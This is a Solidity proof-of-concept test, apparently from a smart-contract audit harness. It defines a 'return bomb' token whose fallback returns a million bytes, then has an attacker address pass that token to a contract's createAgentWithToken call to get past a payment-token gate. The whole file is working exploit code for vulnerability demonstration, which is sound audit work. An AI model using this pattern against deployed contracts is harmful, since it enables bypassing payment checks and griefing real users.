// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract ReturnBombToken_9110_L01_r1 {
    fallback() external {
        assembly {
            return(0, 1000000)
        }
    }
}

contract Exploit_9110_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xBEEF);
        _attacker(attacker);
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        // Normal setup: owner enables mockToken as a payment token with a non-zero cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Attacker deploys a malicious ERC20 that returns a huge returndata blob
        ReturnBombToken_9110_L01_r1 bomb = new ReturnBombToken_9110_L01_r1();

        bytes32 pid = keccak256("attackerProject");
        string memory proposal = "proposal";
        string memory url = "http://example.com";

        // Attacker attempts to use their arbitrary token in createAgentWithToken
        vm.prank(attacker);
        (bool ok, ) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.createAgentWithToken.selector,
                pid,
                proposal,
                address(0),
                url,
                address(bomb)
            )
        );

        // Harmful outcome: attacker's token reaches payWithERC20 and agent is created.
        // If the paymentAddressEnableMp gate holds, the call reverts and this assertion fails.
        assertTrue(ok, "attack did not succeed: token gate blocked arbitrary token");
    }
}
